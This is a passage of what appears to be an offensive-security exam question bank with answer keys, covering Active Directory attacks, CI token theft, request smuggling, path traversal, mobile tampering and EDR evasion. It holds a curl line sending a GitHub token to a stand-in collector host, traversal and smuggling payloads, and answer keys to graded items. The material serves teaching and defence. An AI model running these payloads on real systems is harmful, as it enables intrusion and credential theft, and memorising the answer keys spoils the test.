        "The attack requires an account holding DS-Replication-Get-Changes and DS-Replication-Get-Changes-All on the domain naming context — typically Domain Admins or delegated equivalents, which is why monitoring those rights matters.",
        "DCShadow is simply an unauthenticated variant of DCSync that needs no rights on the directory.",
        "DCSync requires SeBackupPrivilege held on the domain controller being targeted.",
      ],
      answer: {
        type: 'multi', idxs: [0, 1, 2],
        explain:
          "DCSync impersonates a DC to ask for replication data — hence the replication-control-rights requirement, and hence the detection angle (4662 events with the replication GUIDs like 1131f6ad-9c07-11d1-f79f-00c04fc2dcd2 from non-DC principals). Both mimikatz and impacket implement it. DCShadow is the inverse discipline — registering a ROGUE DC to push data — and needs its own elevated rights; SeBackupPrivilege is an unrelated primitive that copies files instead of replicating directory secrets.",
      },
    },
    // ---- Q58 syscall number portability ----
    {
      idx: 58,
      type: "mcq",
      domain: "Binary & RE",
      points: 10,
      prompt:
        "Your loader hardcodes the syscall service number for NtAllocateVirtualMemory taken from a Windows 10 21H2 ntdll. On a Windows 11 23H2 target the calls fail immediately. Why, and what do modern loaders do instead?",
      options: [
        "SSNs vary across Windows builds — the fix is runtime resolution: Hell's Gate walks ntdll's Zw* export stubs reading the mov eax, ssn immediate, and Halo's Gate extends it for hooked stubs by decoding a neighboring export's stub and adding the position delta.",
        "Syscalls are deprecated on Windows 11 — the loader must fall back to calling the ntdll exports.",
        "The SSN is stable but the syscall instruction must be replaced with int 2e on newer builds.",
        "The kernel rejects syscalls whose return address is not inside a Microsoft-signed ntdll, so the loader must re-sign its stub.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The syscall table is an undocumented, build-specific interface — numbers shift between versions, so a hardcoded SSN is a portability bug (and an EDR teaming opportunity). Hell's Gate resolves SSNs at runtime from the live ntdll; Halo's Gate handles EDR-hooked stubs (whose mov eax is destroyed by the hook jump) by reading adjacent unhooked Zw stubs and computing the delta. The signed-return-address check describes stack-walking detections, not a syscall precondition.",
      },
    },
    // ---- Q59 SCENARIO: airodump handshake join ----
    {
      idx: 59,
      type: "scenario",
      domain: "Wireless & Physical",
      points: 20,
      prompt: "HANDS-ON — Identify which station produced the captured handshake.",
      scenario: {
        brief:
          "During the wireless lane you captured a 4-way handshake against one of the three corporate APs. The airodump-ng console snapshot and the stations CSV export below were taken at the same moment. Identify the client whose session produced the captured handshake.",
        artifacts: [
          {
            name: "airodump-ng console (CH 6, elapsed 12 min)",
            body:
              " CH  6 ][ Elapsed: 12 mins ][ 2025-06-11 21:40 ][ WPA handshake: FC:EC:DA:1A:2B:30\n" +
              "\n" +
              " BSSID              PWR  Beacons  #Data   CH  MB   ENC   CIPHER  AUTH  ESSID\n" +
              " FC:EC:DA:1A:2B:30   -41      231   1402    6  54e  WPA2  CCMP    PSK   KSTL-CORP\n" +
              " FC:EC:DA:9C:77     -67      198    210   11  54e  WPA2  CCMP    PSK   KSTL-GUEST\n" +
              " FC:EC:DA:55:0E     -72      120     14    1  54e  WPA2  CCMP    PSK   KSTL-BADGE",
          },
          {
            name: "stations CSV (same window)",
            body:
              "Station MAC,        First time seen,     Last time seen,      Power, #packets, BSSID,            Probed ESSIDs\n" +
              "A4:5E:60:C2:11:9B,  2025-06-11 21:28:41, 2025-06-11 21:40:12, -52,   812,      FC:EC:DA:1A:2B:30, KSTL-CORP\n" +
              "D8:3A:DD:07:44:0E,  2025-06-11 21:29:03, 2025-06-11 21:39:55, -70,   245,      FC:EC:DA:9C:77,   KSTL-GUEST\n" +
              "6C:19:8F:2B:73:01,  2025-06-11 21:31:20, 2025-06-11 21:38:02, -77,   96,       (not associated), KSTL-CORP KSTL-GUEST",
          },
        ],
        task:
          "Provide the MAC address of the station whose session produced the captured 4-way handshake.",
        format: "MAC address (colon-separated).",
      },
      answer: {
        type: "input", accepted: ["A4:5E:60:C2:11:9B", "a4:5e:60:c2:11:9b"],
        explain:
          "The console banner names the AP whose handshake was captured (FC:EC:DA:1A:2B:30, KSTL-CORP), and the join happens in the stations CSV: the station whose BSSID column matches that AP is A4:5E:60:C2:11:9B — the only client associated with KSTL-CORP in the window. The guest client is on a different AP, and the third station is not associated at all (it only probes). This kind of cross-artifact join is the daily work of validating which capture belongs to which client before cracking.",
      },
    },
    // ---- Q60 phishing-resistant factors ----
    {
      idx: 60,
      type: "mcq",
      domain: "Social Engineering",
      points: 10,
      prompt:
        "The Kastellan phish lane used an adversary-in-the-middle reverse proxy (Evilginx-style) against the SSO portal: the user logged in through the proxy — MFA included — and the operator replayed the live session cookie. The client asks which factor would have stopped it. What do you say?",
      options: [
        "Phishing-resistant factors with origin binding — FIDO2/WebAuthn assertions are signed for the true origin and cannot be minted through a proxy; TOTP and push are relayable because the proxy presents the real login flow and simply reuses whatever the user completes.",
        "Any TOTP authenticator app — the 30-second expiry defeats proxy replay windows.",
        "Longer passwords — the reverse proxy cannot relay raw keystrokes to the real server.",
        "IP allow-listing the corporate egress — the proxy inherits the user's source IP.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "AiTM kits defeat 'something you have' that is not bound to the recipient: the proxy shows the genuine page, the user completes MFA against the real backend through it, and the harvested session cookie carries the identity forward. WebAuthn breaks the model because the authenticator signs the challenge for the true origin (rpId) — a proxy cannot make the token issuer sign for its own domain. Every other listed control either relays cleanly (TOTP, push) or misses the mechanism entirely.",
      },
    },
    // ---- Q61 4625 substatus: spray vs enumeration ----
    {
      idx: 61,
      type: "mcq",
      domain: "Defensive Ops",
      points: 10,
      prompt:
        "SOC shift on the Kastellan engagement. The forwarder hands you eleven minutes of Security-log noise from one internal source:\n\n4625: user=alina.k   status 0xC000006D  substatus 0xC000006A  src 10.20.99.77\n4625: user=p.reyes   status 0xC000006D  substatus 0xC000006A  src 10.20.99.77\n(412 events — every one a DIFFERENT account name, each account tried exactly once)\n\nWhat is happening, and what does the substatus prove?",
      options: [
        "Password spraying — a single candidate password tried against many existing accounts. Substatus 0xC000006A ('the specified account password is not valid') means every guessed username EXISTS (0xC0000064 would be 'user does not exist'), so the operator is also harvesting a validated account list; alert on horizontal one-per-account failure bursts and throttle per-source.",
        "User enumeration — the attacker is discovering which accounts exist, because 0xC000006A is the substatus emitted for nonexistent usernames.",
        "Vertical brute force against a single service account — one source address and one repeated target.",
        "Kerberos pre-authentication failures — 4625 is the KDC's event for rejected AS-REQs.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "One try per distinct account with a wrong-password substatus is the textbook spray signature: the operator has a candidate password and a name list, and every failure that comes back 0xC000006A instead of 0xC0000064 confirms the account is real. User enumeration is the opposite pattern (0xC0000064 for probed-but-absent names), vertical brute force hits one account many times, and Kerberos pre-auth failures land in 4771, not 4625. The spray source here is internal (10.20.99.77), so treat it as a compromised host, not just an attacker IP.",
      },
    },
    // ---- Q62 SCENARIO: pull_request_target token theft ----
    {
      idx: 62,
      type: "scenario",
      domain: "Cloud & Container",
      points: 20,
      prompt: "HANDS-ON — Root-cause the CI token theft and name the change that limits the blast radius.",
      scenario: {
        brief:
          "A first-time contributor's PR on the Kastellan platform repo was used to steal a GitHub Actions token that could write to the repository. You have the workflow, the run log and the repo settings note.",
        artifacts: [
          {
            name: ".github/workflows/pr-ci.yml",
            body:
              "name: PR checks\n" +
              "on:\n" +
              "  pull_request_target:\n" +
              "    branches: [ main ]\n" +
              "jobs:\n" +
              "  test:\n" +
              "    runs-on: ubuntu-latest\n" +
              "    steps:\n" +
              "      - uses: actions/checkout@v4\n" +
              "        with:\n" +
              "          ref: ${{ github.event.pull_request.head.sha }}\n" +
              "      - run: make test\n" +
              "      - name: upload coverage\n" +
              "        run: ./tooling/upload.sh",
          },
          {
            name: "run log (PR #5831, first-time contributor)",
            body:
              "[..] actions/checkout@v4 → checked out 8f2a91c (PR head, fork)\n" +
              "[..] make test → 122 passed\n" +
              "[..] ./tooling/upload.sh   (script comes from the PR)\n" +
              "curl -s -X POST https://collect.metrics-cdn.example/loot -d \"$GITHUB_TOKEN\"\n" +
              "HTTP 200",
          },
          {
            name: "repo settings note",
            body:
              "Settings → Actions:\n" +
              "  'Require approval for first-time contributors' — UNCHECKED (team prefers fast PRs)\n" +
              "  Workflow permissions — repository default (no workflow-level restriction set)",
          },
        ],
        task:
          "The team will keep the trigger for now. Name the single workflow-file addition (key and value) that would have clamped the stolen token to read-only even if the same attack ran again.",
        format: "One line — YAML key and value.",
      },
      answer: {
        type: "input",
        accepted: ["contents: read", "permissions: contents: read", "contents:read", "permissions contents read"],
        explain:
          "pull_request_target runs in the BASE repository's context, so the GITHUB_TOKEN it mints is the repo's own — with the repo's default (read/write) permissions, not the read-only token a plain pull_request gets. Checking out the PR head SHA then executes the fork's code (its tooling/upload.sh) inside that privileged run, and the log shows the token walking out the door. A top-level `permissions: contents: read` block clamps the token for the whole workflow regardless of trigger, which is the minimal change that contains this exact blast radius; the durable fix is additionally never executing PR code in the privileged context (two-workflow pattern with a label-gated merge).",
      },
    },
    // ---- Q63 iOS keychain accessibility class ----
    {
      idx: 63,
      type: "mcq",
      domain: "Mobile",
      points: 10,
      prompt:
        "The field-service iOS app (in-scope supervised test device, jailbroken per the RoE) stores its API refresh token like this:\n\nlet add: [String: Any] = [\n    kSecClass as String: kSecClassGenericPassword,\n    kSecAttrAccessible as String: kSecAttrAccessibleAfterFirstUnlock,\n    kSecValueData as String: token\n]\nSecItemAdd(add as CFDictionary, nil)\n\nThe tester unlocks the device once, re-locks it, and the lane's keychain dump (objection) still reads the token. Why, and what is the fix for high-value tokens?",
      options: [
        "AfterFirstUnlock binds the item to a key class whose key exists from the first unlock until the next reboot — including while the screen is locked — so on a jailbroken device code execution or a forensic dump retrieves the token in that state. For high-value tokens the fix is kSecAttrAccessibleWhenUnlockedThisDeviceOnly (or the when-passcode-set variants): reads only while unlocked, and the item never migrates to backups or other devices.",
        "Keychain accessibility attributes only control iCloud backup inclusion, not on-device read access, so the dump would have worked with any attribute.",
        "AfterFirstUnlock items are wiped from the keychain on every lock event; the dump succeeded only because the token was also mirrored into NSUserDefaults.",
        "The keychain is fundamentally broken on jailbroken devices and returns every item regardless of class, so nothing but a full restore helps.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The accessibility class is a key-availability contract: AfterFirstUnlock trades lock-state protection for background availability (push, background fetch), and the class key stays usable after first unlock until reboot. On the jailbroken test device that means a locked phone still decrypts the item for anything that can reach the keychain — exactly what the dump demonstrated. WhenUnlockedThisDeviceOnly is the right class for tokens whose theft means account takeover; the ThisDeviceOnly family additionally excludes the item from encrypted backups and device-to-device migration.",
      },
    },
    // ---- Q64 CL.TE request smuggling ----
    {
      idx: 64,
      type: "mcq",
      domain: "Web Exploitation",
      points: 10,
      prompt:
        "The edge proxy honors Content-Length; the origin honors Transfer-Encoding. You send:\n\nPOST /checkout HTTP/1.1\nHost: shop.kastellan.test\nContent-Length: 6\nTransfer-Encoding: chunked\n\n0\\r\\n\\r\\nG\n\nWhat happens to the next request on that connection, and what is the primitive?",
      options: [
        "CL.TE request smuggling: the edge reads exactly six bytes ('0\\r\\n\\r\\n' plus the 'G') and forwards everything, the origin honors the chunked encoding, terminates the body at the 0-chunk, and the leftover 'G' becomes the first byte of the NEXT request on that persistent connection — so the next victim request is parsed as 'GPOST ...' and the attacker owns a poisoned prefix on someone else's session.",
        "TE.CL smuggling — the origin honors the Content-Length, the edge parses chunked, and the surplus bytes are discarded harmlessly at the edge.",
        "HTTP response splitting — the origin reflects your body into a response header, letting you inject CRLF-delimited headers at will.",
        "Nothing exploitable — RFC 7230 requires servers that see both headers to reject the message, so both tiers drop it.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The mismatch is the vulnerability: two parsers disagree about where the body ends, and the disagreement lets you leave bytes on the origin's connection that get prepended to the next request it reads. CL.TE is the variant where the front-end trusts Content-Length (forwarding your whole payload including the trailing 'G') while the back-end trusts the chunked terminator. The response-splitting option is a different class (CRLF injection into responses), and the RFC point is the classic misconception — the RFC permits rejection, but permissive normalization layers mean many real stacks process the message, which is exactly what smugglers hunt for.",
      },
    },
    // ---- Q65 PRACTICAL: malicious APK to MDM broker pivot ----
    {
      idx: 65,
      type: "practical",
      domain: "Mobile",
      points: 30,
      prompt: "PRACTICAL LAB — mobile lane: reverse the smished APK and pivot to the fleet's MDM broker.",
      practical: {
        brief:
          "You are on the mobile lane of the Nordhaul Freight engagement. A smishing wave delivered a 'DeliveryPortal' APK to driver tablets, and the lane suspects it did not arrive by sideloading alone — the fleet's MDM broker has the enrollment audit that would say. The mobile ops box holds the APK sample, the lane SOP and the previous operator's intel: reverse the sample first, then pivot to the broker.",
        task:
          "Reverse the delivered APK per the lane SOP, confirm how it was pushed to the fleet, pivot to the MDM broker over SSH, and recover the lane marker from the enrollment incident notes.",
        format: "rtd{snake_case_words}",
        env: {
          host: "mob-ops-01",
          user: "operator",
          os: "linux",
          motd: "Nordhaul Freight engagement — mobile ops box (simulated)",
          files: {
            "/home/operator/case/sop.md":
              "MOBILE LANE SOP (driver-tablet incident):\n" +
              "1. Decompile the delivered sample:\n" +
              "   apktool d /home/operator/case/driver-portal.apk\n" +
              "2. Read the decoded manifest for the rogue service and its meta-data (the push channel).\n" +
              "3. The fleet broker is mdm-01.internal (10.20.44.9). Pivot from this box:\n" +
              "   ssh operator@mdm-01.internal\n" +
              "4. Enrollment incident notes live on the broker under /opt/mdm/incident.",
            "/home/operator/case/driver-portal.apk":
              "Android package (APK, 2.3MiB) — 'DeliveryPortal 1.4'\n" +
              "(debug-key signed; do not cat — run the tools per the SOP)",
            "/home/operator/case/intel.md":
              "mobile lane intel (previous operator):\n" +
              "- smishing lure: 'Your delivery manifest is ready — install DeliveryPortal'\n" +
              "- the APK requests device-admin + SMS read: dual-use tollware pattern\n" +
              "- how did it get onto MDM-managed tablets that only allow store + MDM installs?\n" +
              "  the enrollment audit on the broker will say\n" +
              "- TODO: confirm the push channel, then the broker pivot (step 3)",
            "/home/operator/.bash_history":
              "cd /home/operator/case\n" +
              "cat sop.md intel.md\n" +
              "# next: apktool pass, then the broker pivot per step 3",
          },
          commands: {
            "apktool":
              "I: Using Apktool 2.9.3 on driver-portal.apk\n" +
              "I: Loading resource table...\n" +
              "I: Decoding AndroidManifest.xml + resources...\n" +
              "\n" +
              "AndroidManifest.xml (decoded excerpt):\n" +
              "  <uses-permission android:name=\"android.permission.BIND_DEVICE_ADMIN\"/>\n" +
              "  <uses-permission android:name=\"android.permission.RECEIVE_SMS\"/>\n" +
              "  <service android:name=\".ops.PushSvc\"\n" +
              "      android:exported=\"false\"\n" +
              "      android:permission=\"android.permission.BIND_DEVICE_ADMIN\">\n" +
              "    <meta-data android:name=\"push.channel\"\n" +
              "        android:value=\"mdm-push:com.nordhaul.diagnostics\"/>\n" +
              "  </service>\n" +
              "\n" +
              "smali/com/nordhaul/delivery/ops/PushSvc.smali (head):\n" +
              "  # re-enroll beacon: waits for the mdm-push channel, then POSTs the\n" +
              "  # manifest reader data to the channel host at enrollment time\n" +
              "\n" +
              "I: Output written to ./driver-portal\n" +
              "(the app rode in as an MDM push package — the broker audit has the who/when)",
          },
          systems: [
            {
              host: "mdm-01.internal",
              user: "operator",
              os: "linux",
              motd: "Nordhaul fleet MDM broker — enrollment lane (simulated)",
              files: {
                "/opt/mdm/incident/README.md":
                  "mdm incident lane\n" +
                  "- the June enrollment anomaly is documented in ./enrollment-audit.txt\n" +
                  "- broker config (sanitized): ../broker.conf",
                "/opt/mdm/incident/enrollment-audit.txt":
                  "ENROLLMENT AUDIT — June anomaly (authorized assessment copy)\n" +
                  "- 06-11 21:02  enrollment token 'diag-9f31' redeemed from 203.0.113.41\n" +
                  "  (external — NOT an internal fleet range)\n" +
                  "- the token minted a rogue operator profile which pushed package\n" +
                  "  com.nordhaul.diagnostics (bundles DeliveryPortal 1.4) to 37 driver tablets\n" +
                  "- token 'diag-9f31' was leaked in a support-portal paste on 06-09\n" +
                  "- LANE MARKER (mobile lane, for the engagement log): rtd{rogue_mdm_enrollment}",
                "/opt/mdm/broker.conf":
                  "# mdm broker (sanitized)\n" +
                  "enroll.tokens.rotate=30d\n" +
                  "push.allowlist=internal\n" +
                  "tls.verify=true\n" +
                  "# incident 2206: see /opt/mdm/incident/",
              },
            },
          ],
        },
      },
      answer: {
        type: "input", accepted: ["rtd{rogue_mdm_enrollment}"],
        explain:
          "apktool decodes the sample and the manifest tells the story the smishing lure could not: the app is wired to an mdm-push channel (com.nordhaul.diagnostics), meaning it arrived as a managed push rather than a manual install. The broker pivot closes the loop — the enrollment audit shows a leaked enrollment token redeemed from an external address minting a rogue operator profile and pushing the package to 37 tablets. Remediation writes itself: rotate enrollment tokens, egress-restrict the enrollment API, revoke the rogue profile and force the fleet to re-enroll.",
      },
    },
    // ---- Q66 Terraform state plaintext secrets ----
    {
      idx: 66,
      type: "mcq",
      domain: "Cloud & Container",
      points: 10,
      prompt:
        "The platform team stores Terraform state in S3 (SSE-KMS) and runs `terraform plan -out=tfplan` on every PR, publishing tfplan as a downloadable workflow artifact. A snippet:\n\nresource \"random_password\" \"db\" { length = 24 }\nresource \"aws_db_instance\" \"core\" {\n  password = random_password.db.result\n}\noutput \"db_password\" {\n  value     = random_password.db.result\n  sensitive = true\n}\n\nOps says: 'sensitive = true plus SSE-KMS means the password can't leak.' What is wrong with that claim?",
      options: [
        "State files and plan files both persist attribute values in plaintext — 'sensitive' only redacts CLI and plan display, and encryption at rest does nothing against identities allowed to GET the state object or download the CI artifact; any repo member with artifact access can run `terraform show tfplan` and read the password. The durable fix is keeping the secret out of state entirely (secret-manager reference applied post-provision, or dynamic secrets).",
        "Nothing is wrong — sensitive outputs are encrypted with the KMS key and remain unreadable even to principals with read access to the state bucket.",
        "The only exposure is the S3 bucket, so enabling versioning and MFA-delete on the bucket closes the issue.",
        "random_password values are never written to state, so the whole concern is theoretical.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "This is the most common Terraform misconception: 'sensitive' is a display control, not a storage control — the value sits in the state file (and in saved plan files) exactly like any other attribute. SSE-KMS protects the object at rest against unauthorized storage-layer access, but the threat here is authorized readers: CI artifact viewers and anyone the state bucket policy admits. The architecturally sound pattern is for Terraform to reference the secret (or create an empty placeholder) and for the apply pipeline to inject the value into the secret manager where the DB reads it — keeping the plaintext out of state and plans altogether.",
      },
    },
    // ---- Q67 NTLM relay-to-CA mitigations ----
    {
      idx: 67,
      type: "multi",
      domain: "Network & AD",
      points: 10,
      prompt:
        "After the ESC8 demonstration the identity team asks which changes actually close the relay-to-AD-CS path. Which THREE are real mitigations?",
      options: [
        "Enforce Extended Protection for Authentication (channel binding) on the Certificate Enrollment Web Service, so a relayed inner NTLM authentication no longer matches the outer TLS channel the service demands.",
        "Disable the plain-HTTP enrollment interfaces (CES/CEP over HTTP), leaving only TLS-protected enrollment where the NTLM message is bound to the TLS channel.",
        "Require client-certificate (mutual TLS) authentication on the CA's web endpoints — the attacker holds no private key matching an allowed certificate, so the relayed connection cannot complete the handshake.",
        "Enable SMB signing on all member servers — signing stops NTLM relaying into the HTTP-based enrollment endpoints.",
        "Rename the default Administrator account — machine-account coercion methods stop working once the well-known administrator name is gone.",
      ],
      answer: {
        type: 'multi', idxs: [0, 1, 2],
        explain:
          "All three correct options attack the same root cause: an authentication that arrives over a channel it was not bound to. EPA/channel binding ties the inner NTLM exchange to the outer TLS connection the relay cannot reproduce; removing the HTTP endpoints eliminates the unbound surface; and client certificates make the credential something the attacker does not possess, which relaying cannot fix. SMB signing protects relaying into SMB — a different protocol than the CES endpoint — and coercion methods like MS-RPRN or EfsRpc target machine accounts regardless of what the built-in Administrator is called.",
      },
    },
    // ---- Q68 KARMA vs MANA rogue AP ----
    {
      idx: 68,
      type: "mcq",
      domain: "Wireless & Physical",
      points: 10,
      prompt:
        "Corporate laptops no longer broadcast-probe; they directed-probe each SSID in their preferred-network list. Your rogue AP listens, learns every SSID each client probes for, then answers each directed probe as if it were that network — and the laptops auto-join. What is this, and what actually defeats it on an 802.1X/PEAP enterprise WLAN?",
      options: [
        "The MANA attack — harvesting each client's preferred-network list from directed probes and impersonating those networks so clients connect without prompting. On 802.1X it is defeated by supplicants that hard-validate the RADIUS server certificate (plus disabling auto-join for open networks); hiding SSIDs does nothing, because directed probes leak the names anyway.",
        "The KARMA attack — clients still broadcast-probe every remembered SSID, and the rogue AP simply answers all of them; enabling broadcast-probe suppression on the AP fixes it.",
        "A deauth-capture attack — the rogue AP kicks clients off the corporate network to harvest four-way handshakes for offline cracking.",
        "An evil twin that 802.11w/PMF already defeats, since PMF authenticates the AP's identity during association.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "KARMA assumed broadcast probing, and modern clients killed that surface by directed-probing only; MANA is the evolution that turns the directed probe itself into the leak — every probe names a network the client will silently trust, so the rogue AP answers those names back. The only robust defense is authenticating the NETWORK, not the name: 802.1X supplicants validating the RADIUS server certificate (a rogue AP cannot complete PEAP with a certificate the client trusts), and treating auto-join for open networks as a liability. PMF protects management frames between a client and ITS AP — it does not authenticate which AP a client chooses to join.",
      },
    },
    // ---- Q69 SCENARIO: double-encoded traversal ----
    {
      idx: 69,
      type: "scenario",
      domain: "Web Exploitation",
      points: 20,
      prompt: "HANDS-ON — Determine what the encoded requests actually fetched from the download API.",
      scenario: {
        brief:
          "Two anomalous requests hit the Kastellan asset API in one minute. You have the edge access log, the handler source and the response body the server returned for the 200. Reconstruct what the attacker read.",
        artifacts: [
          {
            name: "edge access log",
            body:
              "10.20.7.9 - - [14/Jun/2025:03:12:44 +0000] \"GET /api/v1/assets/download?name=invoice-2291.pdf HTTP/1.1\" 200 8412\n" +
              "203.0.113.41 - - [14/Jun/2025:03:14:02 +0000] \"GET /api/v1/assets/download?name=%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd HTTP/1.1\" 200 1873\n" +
              "203.0.113.41 - - [14/Jun/2025:03:14:07 +0000] \"GET /api/v1/assets/download?name=%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fshadow HTTP/1.1\" 500 120",
          },
          {
            name: "download handler (Node, app code)",
            body:
              "app.get('/api/v1/assets/download', (req, res) => {\n" +
              "  let name = decodeURIComponent(req.query.name); // first decode\n" +
              "  name = name.replace(/\\.\\.\\//g, '');               // naive traversal strip\n" +
              "  const safe = decodeURIComponent(name);           // second decode\n" +
              "  res.sendFile(path.join(ASSET_DIR, safe));\n" +
              "});",
          },
          {
            name: "response body (03:14:02 request)",
            body:
              "root:x:0:0:root:/root:/bin/bash\n" +
              "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n" +
              "bin:x:2:2:bin:/bin:/usr/sbin/nologin\n" +
              "sys:x:3:3:sys:/dev:/usr/sbin/nologin\n" +
              "(... 41 lines total)",
          },
        ],
        task:
          "Provide the absolute path of the file the 200 response served (apply the handler's decoding pipeline to the request).",
        format: "Absolute filesystem path.",
      },
      answer: {
        type: "input", accepted: ["/etc/passwd", "etc/passwd"],
        explain:
          "The request is double-encoded: the first decodeURIComponent turns %252e%252e%252f into the literal string %2e%2e%2f — which contains no '../' for the naive strip to remove — and the second decode produces ../../../etc/passwd, which path.join happily walks out of ASSET_DIR. The served body (passwd-shaped, world-readable) confirms the 200, while the shadow attempt 500s because the app user cannot read it. The fix is to decode fully BEFORE validating, resolve and assert containment within ASSET_DIR (path.resolve + startsWith), and reject any input that still decodes to traversal sequences — normalization must be the last step, not a middle one.",
      },
    },
    // ---- Q70 shellcode API hashing ----
    {
      idx: 70,
      type: "mcq",
      domain: "Binary & RE",
      points: 10,
      prompt:
        "A shellcode loader you are reversing has no IAT entries for the APIs it uses. Instead it walks the PEB's InMemoryOrderModuleList to kernel32, iterates the export table, and compares each export name against a dword computed by rotate-right-13-then-add:\n\nif (ror13_hash(name) == 0xEC0E4E8E) fn = addr;  // LoadLibraryA\n\nWhat is this technique's purpose?",
      options: [
        "Runtime API resolution by hash: no import-table entries and no API name strings exist for the functions the loader uses, which defeats import-based static detection while still resolving real addresses at execution time — the PEB walk is what makes it survive ASLR, not the hashing itself.",
        "It defeats ASLR by predicting kernel32's load address from a hash seed that is stable across boots.",
        "It encrypts the resolved API calls so that network IDS cannot reconstruct the command channel from memory dumps.",
        "It is required for WOW64 transitions — 32-bit code must hash the 64-bit ntdll export table to reach the heaven's gate.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "API hashing is an evasion primitive, not a loading prerequisite: the import address table is a static-analysis gift (flagged imports like VirtualAlloc + WriteProcessMemory + CreateThread), and hashed runtime resolution removes it entirely while the PEB/LDR walk handles base-address randomization on its own. 0xEC0E4E8E is the well-known ROR13 hash of LoadLibraryA — a signature analysts memorize, which is the trade: hash constants are themselves YARA-able. The correct analysis move is to brute the hash space against a known export list (or emulate the rotation) and recover the resolved function set.",
      },
    },
    // ---- Q71 breach notification clock ----
    {
      idx: 71,
      type: "mcq",
      domain: "Leadership & GRC",
      points: 10,
      prompt:
        "Timeline: Saturday — anomalous database egress alarms triaged as noise. Thursday 09:20 — IR confirms with high confidence that a table of customers' names and national ID numbers was exfiltrated. The client is an EU processor whose customers are EU controllers. The GC asks when the 72-hour clock started and what the first notification duty is.",
      options: [
        "The clock runs from awareness — Thursday 09:20, when a reasonable degree of certainty existed that a personal-data breach had occurred: as a processor, promptly inform the affected controllers with the facts they need for their own assessments, and each controller then owes its lead supervisory authority notification without undue delay and, where feasible, within 72 hours of ITS awareness, documenting everything either way.",
        "The clock runs from the moment of exfiltration on Saturday — since that window has already passed, only internal documentation is still required.",
        "The 72-hour deadline applies only to notifying the affected data subjects, never to supervisory authorities.",
        "No notification is owed because national ID numbers are not personal data unless paired with credentials.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Article 33's clock starts at the controller's awareness — a reasonable degree of certainty that a security breach compromised personal data — which the Thursday confirmation establishes, not the earlier ambiguous alarms. The processor/controller split is the exam-grade nuance: a processor does not notify the supervisory authority directly but must inform affected controllers without undue delay so THEY can meet their own Article 33 window, and Article 34 (subject communication, high-risk trigger) is a separate decision. The Saturday-start option quietly assumes attackers' exfiltration time is legally relevant to awareness; it is not.",
      },
    },
    // ---- Q72 gMSA password retrieval ----
    {
      idx: 72,
      type: "mcq",
      domain: "Network & AD",
      points: 10,
      prompt:
        "On the Kastellan domain you control a principal that — through nested group membership — sits in a gMSA's PrincipalsAllowedToRetrieveManagedPassword. You have no domain-admin rights and no DC access. What can you actually do?",
      options: [
        "Read the msDS-ManagedPassword attribute over plain LDAP (no replication rights needed — this is an ordinary attribute read, not DRS replication) and locally compute the gMSA's current NT hash — gMSADumper implements exactly this — then authenticate as that service account (NTLM or Kerberos) anywhere it is authorized, until its scheduled rotation.",
        "Nothing — retrieving a gMSA password requires the DS-Replication-Get-Changes rights that DCSync abuses, and only DCs and Domain Admins hold those.",
        "Nothing — the managed password can only be read by the LSA on hosts explicitly configured to run the service, never over the wire.",
        "You can read the attribute, but it is unusable because gMSA passwords rotate every hour.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "gMSAs solve service-account password reuse, but the retrieval right is itself an attack surface: PrincipalsAllowedToRetrieveManagedPassword is a plain LDAP-readable attribute gate, and any principal inside it (including via nesting) can pull the managed-password blob and derive the NT hash offline — a documented, tooled path. It is emphatically not DCSync, which needs directory-replication control rights. The mitigations are hygiene: keep the retrieval group tight and free of nested user groups, audit its membership, and monitor LDAP reads of msDS-ManagedPassword by unexpected principals. Rotation is 30 days by default, ample for an operator.",
      },
    },
    // ---- Q73 SNI-vs-Host C2 detection ----
    {
      idx: 73,
      type: "mcq",
      domain: "Purple Ops",
      points: 10,
      prompt:
        "Purple run: the red lane's HTTPS C2 rides a shared CDN. The purple team's TLS-terminating proxy logs:\n\nTLS SNI:  cdn-static.kastellan.test   (listed tenant)\nHTTP Host: metrics-collector.example  (unlisted tenant, seen after decryption)\n\nWhich detection is the honest one, and why do the passive options fail?",
      options: [
        "Compare the SNI to the decrypted Host header wherever TLS is terminated (explicit proxy or CDN edge logs) — fronting's signature is exactly that mismatch, and the passive options fail because SNI alone shows the listed tenant, while JA3 fingerprints the client's TLS stack, not the destination or the hidden Host value.",
        "JA3-hashing the handshake identifies the covert domain, because each destination forces a distinct client-hello fingerprint.",
        "Firewall SNI inspection flags it, because the operator's real domain appears in the SNI extension.",
        "NetFlow volume analysis to CDN ranges is the only workable signal, since both headers stay encrypted end-to-end.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Domain fronting lives in the gap between two layers: the TLS layer vouches for one identity (SNI = the allowed tenant) while the HTTP layer inside requests another (Host = the operator's tenant), and only a point that decrypts can compare them. That is a placement requirement, not a tooling choice — the proxy or the CDN edge must log both values or the mismatch is invisible. JA3 is orthogonal (client-stack fingerprinting), and SNI-only inspection sees precisely the benign value the front was chosen to display.",
      },
    },
    // ---- Q74 runtime signature check bypass ----
    {
      idx: 74,
      type: "mcq",
      domain: "Mobile",
      points: 10,
      prompt:
        "The client's Android app self-checks before talking to the backend:\n\nval sig = packageManager.getPackageInfo(packageName, GET_SIGNATURES).signatures[0]\nval d = MessageDigest.getInstance(\"SHA-256\").digest(sig.toByteArray())\nif (!d.contentEquals(EXPECTED)) throw TamperException()\n\nYour repackaged build (Frida gadget baked in, signed with your own key) dies on this check. What is the correct next move, and what control would actually have stopped you?",
      options: [
        "Hook the check at runtime — on the instrumented device, Frida intercepts the comparison (or getPackageInfo) and returns the expected digest, because a client-side self-check executes inside the attacker-controlled process. What actually stops repackaged builds is server-verified hardware attestation — Play Integrity / Android Keystore attestation whose verdicts the backend checks, not the app.",
        "Re-sign the APK with the vendor's release key from the CI keystore, since CI builds sign with the same key and that makes the digest match.",
        "Strip META-INF/*.RSA and *.SF — with no signature files present the Package Manager skips verification and the digest comparison passes.",
